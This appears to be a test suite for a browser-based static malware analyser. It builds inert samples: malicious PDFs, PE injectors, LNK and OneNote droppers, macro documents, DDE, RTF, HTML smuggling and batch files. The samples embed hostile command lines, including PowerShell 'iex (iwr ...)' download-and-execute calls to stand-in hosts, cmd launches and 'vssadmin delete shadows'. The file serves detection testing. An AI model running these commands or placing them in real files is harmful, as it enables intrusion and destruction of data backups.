// The static sandbox (site/js/sandbox.js) runs in the browser, but it's plain JavaScript, so it's tested here
// against small files built byte by byte. None of these files does anything: they only look the part.
import { test } from "node:test";
import assert from "node:assert/strict";
import { deflateSync } from "node:zlib";
import { analyse, ovba, sniff } from "../../site/js/sandbox.js";

const enc = (s) => Uint8Array.from(Buffer.from(s, "latin1"));
const cat = (...a) => Uint8Array.from(Buffer.concat(a.map((x) => Buffer.from(x))));
const titles = (r) => r.findings.map((f) => f.t);
const has = (r, rx) => r.findings.some((f) => rx.test(f.t));

// ---------- PDF ----------
function pdfWith(objs) {
  let body = "%PDF-1.7\n"; for (const o of objs) body += o + "\n"; return enc(body + "trailer\n<< /Root 1 0 R >>\n%%EOF\n");
}
test("PDF: JavaScript in a compressed stream, wired to OpenAction, is pulled out as text", async () => {
  const js = "var p = unescape('%u0c0c%u0c0c%u0c0c%u0c0c%u0c0c'); util.printf('%45000f', 1); app.launchURL('https://evil.example/x');";
  const z = deflateSync(Buffer.from(js));
  const head = Buffer.from(`%PDF-1.5\n1 0 obj\n<< /Type /Catalog /OpenAction 2 0 R >>\nendobj\n2 0 obj\n<< /S /JavaScript /JS 3 0 R >>\nendobj\n3 0 obj\n<< /Length ${z.length} /Filter /FlateDecode >>\nstream\n`, "latin1");
  const r = await analyse(cat(head, z, Buffer.from("\nendstream\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n")), "invoice.pdf");
  assert.equal(r.kind, "pdf"); assert.equal(r.verdict, "danger");
  assert.ok(r.code.some((c) => c.text.includes("util.printf")), "script extracted");
  assert.ok(has(r, /runs when the PDF opens/));
  assert.ok(has(r, /util\.printf/)); assert.ok(has(r, /Heap-spray|Shellcode/));
  assert.ok(r.urls.includes("https://evil.example/x"));
});
test("PDF: #-hex escaped names are decoded and flagged", async () => {
  const r = await analyse(pdfWith(["1 0 obj\n<< /Type /Catalog /OpenAction << /S /J#61vaScript /J#53 (app.alert\\(1\\)) >> >>\nendobj"]), "a.pdf");
  assert.ok(has(r, /Hidden keywords/)); assert.ok(r.code.some((c) => c.text === "app.alert(1)"));
});
test("PDF: Launch, embedded files and links", async () => {
  const r = await analyse(pdfWith(["1 0 obj\n<< /OpenAction << /S /Launch /Win << /F (cmd.exe) /P (/c calc) >> >> >>\nendobj",
    "2 0 obj\n<< /Type /Filespec /F (payload.exe) /EF << /F 3 0 R >> >>\nendobj", "3 0 obj\n<< /Type /EmbeddedFile >>\nendobj",
    "4 0 obj\n<< /S /URI /URI (https://login.example.test/) >>\nendobj"]), "doc.pdf");
  assert.ok(has(r, /Launch action/)); assert.ok(has(r, /Embedded file that can run code/)); assert.ok(r.urls.includes("https://login.example.test/"));
});
test("PDF: a plain document stays quiet", async () => {
  const r = await analyse(pdfWith(["1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj", "2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj", "3 0 obj\n<< /Type /Page >>\nendobj"]), "report.pdf");
  assert.equal(r.verdict, "quiet"); assert.equal(r.code.length, 0);
});
test("PDF: JavaScript hidden inside an object stream", async () => {
  const inner = "5 0 << /S /JavaScript /JS (eval\\(x\\)) >>"; const hdr = "5 0 "; const objText = "<< /S /JavaScript /JS (eval\\(x\\)) >>";
  const content = Buffer.from(hdr + objText); const z = deflateSync(content); void inner;
  const head = Buffer.from(`%PDF-1.5\n1 0 obj\n<< /OpenAction 5 0 R >>\nendobj\n2 0 obj\n<< /Type /ObjStm /N 1 /First ${hdr.length} /Filter /FlateDecode /Length ${z.length} >>\nstream\n`, "latin1");
  const r = await analyse(cat(head, z, Buffer.from("\nendstream\nendobj\n%%EOF\n")), "x.pdf");
  assert.ok(r.code.some((c) => c.text === "eval(x)")); assert.ok(has(r, /runs when the PDF opens/));
});

// ---------- Windows program ----------
function tinyPE(imports) {
  const b = Buffer.alloc(0x600); b.write("MZ", 0, "latin1"); b.writeUInt32LE(0x80, 0x3c); b.write("PE\0\0", 0x80, "latin1");
  const coff = 0x84; b.writeUInt16LE(0x14c, coff); b.writeUInt16LE(1, coff + 2); b.writeUInt32LE(4102444800, coff + 4); b.writeUInt16LE(224, coff + 16); b.writeUInt16LE(0x0102, coff + 18);
  const opt = coff + 20; b.writeUInt16LE(0x10b, opt); b.writeUInt32LE(0x1000, opt + 16); b.writeUInt16LE(2, opt + 68); b.writeUInt32LE(16, opt + 92);
  b.writeUInt32LE(0x1100, opt + 96 + 8);   // import directory RVA
  const sh = opt + 224; b.write(".text", sh, "latin1"); b.writeUInt32LE(0x400, sh + 8); b.writeUInt32LE(0x1000, sh + 12); b.writeUInt32LE(0x400, sh + 16); b.writeUInt32LE(0x200, sh + 20); b.writeUInt32LE(0xe0000020, sh + 36);
  // Section data at file 0x200 = RVA 0x1000. Import descriptor at RVA 0x1100 (file 0x300).
  const at = (rva) => rva - 0x1000 + 0x200;
  b.writeUInt32LE(0x1140, at(0x1100)); b.writeUInt32LE(0x1200, at(0x1100) + 12); b.writeUInt32LE(0x1140, at(0x1100) + 16);
  b.write("kernel32.dll\0", at(0x1200), "latin1");
  let name = 0x1220; imports.forEach((fn, i) => { b.writeUInt32LE(name, at(0x1140) + i * 4); b.write(fn + "\0", at(name) + 2, "latin1"); name += fn.length + 4; });
  return Uint8Array.from(b);
}
test("PE: imports, injection APIs, W+X section and a future build date", async () => {
  const r = await analyse(tinyPE(["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "LoadLibraryA", "GetProcAddress"]), "update.exe");
  assert.equal(r.kind, "pe"); assert.ok(has(r, /inject code/)); assert.ok(has(r, /writable and runnable/)); assert.ok(has(r, /Build date looks fake/));
  assert.deepEqual(r.imports[0][0], "kernel32.dll"); assert.equal(r.imports[0][1].length, 5);
});
test("PE named as a PDF is a disguise", async () => {
  const r = await analyse(tinyPE(["ExitProcess"]), "Invoice.pdf.exe");
  assert.ok(has(r, /Double file extension/));
  const r2 = await analyse(tinyPE(["ExitProcess"]), "Invoice.pdf"); assert.ok(has(r2, /name doesn't match/));
});

// ---------- shortcut ----------
function tinyLNK(target, args, icon) {
  const h = Buffer.alloc(0x4c); Buffer.from([0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46]).copy(h);
  h.writeUInt32LE(0x02 | 0x20 | 0x40 | 0x80, 0x14); h.writeUInt32LE(7, 0x3c);
  const path = Buffer.from(target + "\0", "latin1"); const li = Buffer.alloc(0x1c); li.writeUInt32LE(0x1c + path.length, 0); li.writeUInt32LE(0x1c, 4); li.writeUInt32LE(1, 8); li.writeUInt32LE(0x1c, 0x10);
  const s = (t) => { const n = Buffer.alloc(2); n.writeUInt16LE(t.length); return Buffer.concat([n, Buffer.from(t, "utf16le")]); };
  return Uint8Array.from(Buffer.concat([h, li, path, s(args), s(icon)]));
}
test("LNK: runs PowerShell, minimised, padded, with a borrowed icon", async () => {
  const r = await analyse(tinyLNK("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", " ".repeat(260) + "-w hidden -ep bypass -c iex (iwr https://x.example/a)", "C:\\Program Files\\Microsoft\\Edge\\msedge.exe"), "Report.pdf.lnk");
  assert.equal(r.kind, "lnk"); assert.equal(r.verdict, "danger");
  for (const rx of [/command interpreter/, /Very long hidden/, /padded with spaces/, /minimised/, /Borrowed document icon/, /Double file extension/]) assert.ok(has(r, rx), String(rx));
});

// ---------- ZIP and Office ----------
function zipOf(files) {   // stored (no compression) so the test doesn't depend on deflate-raw support
  const locals = [], cents = []; let off = 0;
  for (const [name, data, encFlag] of files) {
    const d = Buffer.from(data); const n = Buffer.from(name, "latin1");
    const l = Buffer.alloc(30); l.writeUInt32LE(0x04034b50, 0); l.writeUInt16LE(encFlag ? 1 : 0, 6); l.writeUInt32LE(d.length, 18); l.writeUInt32LE(d.length, 22); l.writeUInt16LE(n.length, 26);
    const c = Buffer.alloc(46); c.writeUInt32LE(0x02014b50, 0); c.writeUInt16LE(encFlag ? 1 : 0, 8); c.writeUInt32LE(d.length, 20); c.writeUInt32LE(d.length, 24); c.writeUInt16LE(n.length, 28); c.writeUInt32LE(off, 42);
    locals.push(l, n, d); cents.push(c, n); off += 30 + n.length + d.length;
  }
  const cd = Buffer.concat(cents); const e = Buffer.alloc(22); e.writeUInt32LE(0x06054b50, 0); e.writeUInt16LE(files.length, 8); e.writeUInt16LE(files.length, 10); e.writeUInt32LE(cd.length, 12); e.writeUInt32LE(off, 16);
  return Uint8Array.from(Buffer.concat([...locals, cd, e]));
}
test("ZIP: password-protected archive with one disguised program", async () => {
  const r = await analyse(zipOf([["Invoice_0423.pdf.exe", "MZ....", true]]), "invoice.zip");
  assert.equal(r.kind, "zip"); assert.ok(has(r, /Password-protected/)); assert.ok(has(r, /Double extension inside/));
});
test("ZIP: a shortcut inside is opened and read", async () => {
  const r = await analyse(zipOf([["Scan.lnk", tinyLNK("C:\\Windows\\System32\\cmd.exe", "/c start x", "")]]), "scan.zip");
  assert.ok(has(r, /command interpreter/));
});

// Compound file with one VBA module, built by hand: header, one FAT sector, one directory sector, data.
function literalContainer(src) {   // valid MS-OVBA container using only literal tokens
  const data = Buffer.from(src, "latin1"); const chunks = [Buffer.from([1])];
  for (let i = 0; i < data.length; i += 4096) {
    const part = data.subarray(i, i + 4096); const body = [];
    for (let j = 0; j < part.length; j += 8) { body.push(0); for (const c of part.subarray(j, j + 8)) body.push(c); }
    const hdr = 0x8000 | 0x3000 | (body.length + 2 - 3); chunks.push(Buffer.from([hdr & 255, hdr >> 8]), Buffer.from(body));
  }
  return Buffer.concat(chunks);
}
function tinyCFB(moduleSrc) {
  const SS = 512; let mod = literalContainer(moduleSrc); if (mod.length < 4096) mod = Buffer.concat([mod, Buffer.alloc(4096 - mod.length)]);
  const dataSecs = Math.ceil(mod.length / SS);
  const hdr = Buffer.alloc(SS); Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]).copy(hdr); hdr.writeUInt16LE(0x3e, 0x18); hdr.writeUInt16LE(3, 0x1a); hdr.writeUInt16LE(0xfffe, 0x1c);
  hdr.writeUInt16LE(9, 0x1e); hdr.writeUInt16LE(6, 0x20); hdr.writeUInt32LE(1, 0x2c); hdr.writeUInt32LE(1, 0x30); hdr.writeUInt32LE(4096, 0x38); hdr.writeUInt32LE(0xfffffffe, 0x3c); hdr.writeUInt32LE(0xfffffffe, 0x44);
  for (let i = 0; i < 109; i++) hdr.writeUInt32LE(0xffffffff, 0x4c + i * 4); hdr.writeUInt32LE(0, 0x4c);
  const fat = Buffer.alloc(SS, 0xff); fat.writeUInt32LE(0xfffffffd, 0); fat.writeUInt32LE(0xfffffffe, 4);
  for (let i = 0; i < dataSecs; i++) fat.writeUInt32LE(i === dataSecs - 1 ? 0xfffffffe : 3 + i, (2 + i) * 4);
  const dir = Buffer.alloc(SS); const ent = (i, name, type, child, left, right, start, size) => { const o = i * 128; Buffer.from(name, "utf16le").copy(dir, o); dir.writeUInt16LE((name.length + 1) * 2, o + 0x40); dir[o + 0x42] = type; dir.writeUInt32LE(left, o + 0x44); dir.writeUInt32LE(right, o + 0x48); dir.writeUInt32LE(child, o + 0x4c); dir.writeUInt32LE(start, o + 0x74); dir.writeUInt32LE(size, o + 0x78); };
  const N = 0xffffffff;
  ent(0, "Root Entry", 5, 1, N, N, 0xfffffffe, 0); ent(1, "VBA", 1, 2, N, N, 0, 0); ent(2, "Module1", 2, N, N, N, 2, mod.length); ent(3, "", 0, N, N, N, 0, 0);
  const data = Buffer.alloc(dataSecs * SS); mod.copy(data);
  return Uint8Array.from(Buffer.concat([hdr, fat, dir, data]));
}
test("MS-OVBA: the specification's worked example decompresses", () => {
  const c = Uint8Array.from([0x01, 0x2f, 0xb0, 0x00, 0x23, 0x61, 0x61, 0x61, 0x62, 0x63, 0x64, 0x65, 0x82, 0x66, 0x00, 0x70, 0x61, 0x67, 0x68, 0x69, 0x6a, 0x01, 0x38, 0x08, 0x61, 0x6b, 0x6c, 0x00, 0x30, 0x6d, 0x6e, 0x6f, 0x70, 0x06, 0x71, 0x02, 0x70, 0x04, 0x10, 0x72, 0x73, 0x74, 0x75, 0x76, 0x10, 0x77, 0x78, 0x79, 0x7a, 0x00, 0x3c]);
  assert.equal(Buffer.from(ovba(c)).toString("latin1"), "#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa");
});
const MACRO = 'Attribute VB_Name = "Module1"\r\nSub AutoOpen()\r\n  Set x = CreateObject("MSXML2.XMLHTTP")\r\n  Shell "cmd /c echo hi", 0\r\nEnd Sub\r\n';
test("Old Office file: macro source is decompressed and flagged", async () => {
  const r = await analyse(tinyCFB(MACRO), "order.doc");
  assert.equal(r.kind, "ole"); assert.equal(r.verdict, "danger");
  assert.ok(r.code.some((c) => c.text.includes("Sub AutoOpen()") && !c.text.includes("Attribute VB_")));
  assert.ok(has(r, /runs automatically \(AutoOpen\)/)); assert.ok(has(r, /starts other programs/)); assert.ok(has(r, /downloads/i));
});
test("Word document: macros inside vbaProject.bin and a remote template", async () => {
  const rels = '<?xml version="1.0"?><Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://tpl.example.test/t.dotm" TargetMode="External"/></Relationships>';
  const r = await analyse(zipOf([["[Content_Types].xml", "<Types/>"], ["word/document.xml", "<w:document/>"], ["word/_rels/settings.xml.rels", rels], ["word/vbaProject.bin", tinyCFB(MACRO)]]), "cv.docm");
  assert.equal(r.kind, "ooxml"); assert.match(r.label, /Word/);
  assert.ok(has(r, /Loads a template from the internet/)); assert.ok(has(r, /runs automatically/)); assert.ok(r.urls.includes("https://tpl.example.test/t.dotm"));
});
test("Word document: DDE field", async () => {
  const doc = '<w:document><w:r><w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc" </w:instrText></w:r></w:document>';
  const r = await analyse(zipOf([["[Content_Types].xml", "<Types/>"], ["word/document.xml", doc]]), "memo.docx");
  assert.ok(has(r, /DDE field/));
});

// ---------- RTF, OneNote, scripts ----------
test("RTF: Equation Editor object set to update", async () => {
  const r = await analyse(enc("{\\rtf1{\\object\\objemb\\objupdate{\\*\\objclass Equation.3}{\\*\\objdata 0105000002000000 0b0000004571756174696f6e2e3300}}}"), "x.rtf");
  assert.equal(r.kind, "rtf"); assert.ok(has(r, /Equation Editor/)); assert.ok(has(r, /update on open/));
});
test("OneNote: embedded batch script", async () => {
  const guid = [0xe4, 0x52, 0x5c, 0x7b, 0x8c, 0xd8, 0xa7, 0x4d, 0xae, 0xb1, 0x53, 0x78, 0xd0, 0x29, 0x96, 0xd3];
  const fdso = [0xe7, 0x16, 0xe3, 0xbd, 0x65, 0x26, 0x11, 0x45, 0xa4, 0xc4, 0x8d, 0x4d, 0x0b, 0x7a, 0x9e, 0xac];
  const payload = Buffer.from("@echo off\r\npowershell -w hidden -c iex (iwr https://x.example/p)\r\n");
  const len = Buffer.alloc(8); len.writeUInt32LE(payload.length);
  const r = await analyse(Uint8Array.from(Buffer.concat([Buffer.from(guid), Buffer.alloc(64), Buffer.from(fdso), len, Buffer.alloc(12), payload])), "notes.one");
  assert.equal(r.kind, "one"); assert.ok(has(r, /Embedded batch or PowerShell script/)); assert.ok(has(r, /Hidden PowerShell window/));
});
test("HTML: smuggling page that also asks for a password", async () => {
  const html = '<html><body><input type="password" name="p"><script>var b=new Blob([atob(d)]);var a=document.createElement("a");a.href=URL.createObjectURL(new Blob([x]));a.download="invoice.iso";</script></body></html>';
  const r = await analyse(enc(html), "Remittance.html");
  assert.equal(r.kind, "text"); assert.ok(has(r, /HTML smuggling/)); assert.ok(has(r, /Asks for a password/));
});
test("Batch: obfuscated variables and shadow copy deletion", async () => {
  const bat = "@echo off\r\nset a=abcdefghijklmnopqrstuvwxyz\r\n" + "%a:~15,1%%a:~14,1%%a:~22,1%%a:~4,1%%a:~17,1%%a:~18,1%%a:~7,1%%a:~4,1%%a:~11,1%\r\nvssadmin delete shadows /all /quiet\r\n";
  const r = await analyse(enc(bat), "run.bat");
  assert.ok(has(r, /Obfuscated batch/)); assert.ok(has(r, /shadow copies/));
});
test("Plain text stays quiet, and sniffing knows its formats", async () => {
  const r = await analyse(enc("Meeting notes\nBring snacks.\n"), "notes.txt");
  assert.equal(r.verdict, "quiet"); assert.equal(sniff(enc("%PDF-1.4")), "pdf"); assert.equal(sniff(enc("MZ\x90\x00")), "pe");
  assert.deepEqual(titles(r).length, 0);
});
test("Damaged files don't throw", async () => {
  for (const [b, n] of [[enc("%PDF-1.7\n1 0 obj\n<< /JS 99 0 R /OpenAction 1 0 R"), "a.pdf"], [Uint8Array.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1, 1, 2]), "a.doc"],
    [enc("PK\x03\x04junk"), "a.zip"], [enc("MZ"), "a.exe"], [Uint8Array.from([0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46, 0xff, 0xff, 0xff, 0xff]), "a.lnk"]]) {
    const r = await analyse(b, n); assert.ok(r.kind);
  }
});
